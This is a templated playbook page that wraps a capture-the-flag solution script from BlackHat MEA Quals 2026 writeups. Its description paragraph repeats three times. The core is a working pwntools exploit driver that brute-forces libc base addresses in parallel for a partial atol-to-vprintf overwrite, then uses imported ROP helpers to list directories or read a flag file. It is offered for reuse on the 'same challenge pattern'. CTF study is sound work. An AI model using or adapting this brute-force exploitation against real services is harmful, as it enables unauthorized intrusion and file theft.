# brute

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-56631BE2D3C4F20C`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/baiby-pwn/solution/brute.py
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/solution/brute.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

Parallel driver for solve.py's atol->vprintf partial overwrite.

solve.py cycles eight candidates because it assumes libc is mapped on a 2 MiB
boundary -- true only when ld.so is exec'd directly, which is how the local
harness runs the binary.  In the challenge image the normal loader maps libc
page aligned, so bits 12..23 of the base are unknown and the 3-byte overwrite
has 4096 candidates.  Each guess is one short connection, so just run them
concurrently and stop at the first hit.

## Concept

Parallel driver for solve.py's atol->vprintf partial overwrite.

solve.py cycles eight candidates because it assumes libc is mapped on a 2 MiB
boundary -- true only when ld.so is exec'd directly, which is how the local
harness runs the binary.  In the challenge image the normal loader maps libc
page aligned, so bits 12..23 of the base are unknown and the 3-byte overwrite
has 4096 candidates.  Each guess is one short connection, so just run them
concurrently and stop at the first hit.

## Objective

Use the documented brute script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- brute
- binary_exploitation
- Python

## Tools

python, pwntools, file

## Phases

### analysis: Review the documented script

Parallel driver for solve.py's atol->vprintf partial overwrite.

solve.py cycles eight candidates because it assumes libc is mapped on a 2 MiB
boundary -- true only when ld.so is exec'd directly, which is how the local
harness runs the binary.  In the challenge image the normal loader maps libc
page aligned, so bits 12..23 of the base are unknown and the 3-byte overwrite
has 4096 candidates.  Each guess is one short connection, so just run them
concurrently and stop at the first hit.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: brute

Run the documented brute script with challenge-specific values.

```python
#!/usr/bin/env python3
"""Parallel driver for solve.py's atol->vprintf partial overwrite.

solve.py cycles eight candidates because it assumes libc is mapped on a 2 MiB
boundary -- true only when ld.so is exec'd directly, which is how the local
harness runs the binary.  In the challenge image the normal loader maps libc
page aligned, so bits 12..23 of the base are unknown and the 3-byte overwrite
has 4096 candidates.  Each guess is one short connection, so just run them
concurrently and stop at the first hit.
"""
from pwn import *
from concurrent.futures import ThreadPoolExecutor
import itertools
import random
import re
import sys
import threading

import solve
import listdir

FOUND = threading.Event()
LOCK = threading.Lock()
RESULT = {}

def attempt(candidate, mode, flag_path):
    if FOUND.is_set():
        return None
    # pwntools' context is thread-local and worker threads start out as i386,
    # which silently makes flat() emit 4-byte words -- every ROP chain and the
    # fake FILE would be built 32-bit.  Pin it per worker.
    context.update(arch="amd64", bits=64, endian="little", os="linux",
                   log_level="error")
    io = solve.start()
    try:
        libc_base = solve.leak_libc(io, candidate)
        # A hit is rare enough that it must never be lost silently: record it
        # before the (much more fragile) post-leak stage runs.
        print(f"[+] LEAK candidate={candidate:#08x} libc_base={libc_base:#x}",
              flush=True)
        if mode == "list":
            blob = listdir.list_dir(io, libc_base, b"/\0")
            names = listdir.parse_dents(blob)
            payload = ("list", libc_base, names)
        else:
            flag = solve.open_read_write(io, libc_base, flag_path)
            payload = ("flag", libc_base, flag)
        with LOCK:
            if not RESULT:
                RESULT.update(candidate=candidate, payload=payload)
                FOUND.set()
        return payload
    except Exception as exc:
        if "libc_base" in dir():
            print(f"[!] post-leak stage failed: {exc!r}", flush=True)
        return None
    finally:
        io.close()

def run(mode="list", flag_path=None, workers=16, rounds=1):
    # Each attempt is a fresh process with a fresh random base, so one pass over
    # the 4096 candidates only succeeds with probability 1 - 1/e.  Re-shuffle
    # and go again; `rounds` passes miss with probability e**-rounds.
    candidates = []
    for _ in range(rounds):
        chunk = [n << 12 for n in range(0x1000)]
        random.shuffle(chunk)
        candidates += chunk
    done = 0
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = [pool.submit(attempt, c, mode, flag_path) for c in candidates]
        for fut in futures:
            fut.result()
            done += 1
            if FOUND.is_set():
                break
            if done % 512 == 0:
                log.info(f"{done}/{len(candidates)} candidates tried")
    if not RESULT:
        return None
    log.success(f"hit on low24 candidate {RESULT['candidate']:#08x}")
    return RESULT["payload"]

if __name__ == "__main__":
    context.log_level = "error"
    mode = args.MODE or "list"
    path = (args.PATH.encode() + b"\0") if args.PATH else None
    out = run(mode, path, workers=int(args.WORKERS or 16),
              rounds=int(args.ROUNDS or 1))
    if out is None:
        print("[-] no candidate worked")
        sys.exit(1)
    kind, base, data = out
    print(f"[+] libc base: {base:#x}")
    if kind == "list":
        print("[+] entries:", data)
        for n in data:
            if "flag" in n.lower():
                print("[+] FLAG FILE:", n)
    else:
        print("[+] FLAG:", data.decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/baiby-pwn/solution/brute.py`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/solution/brute.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
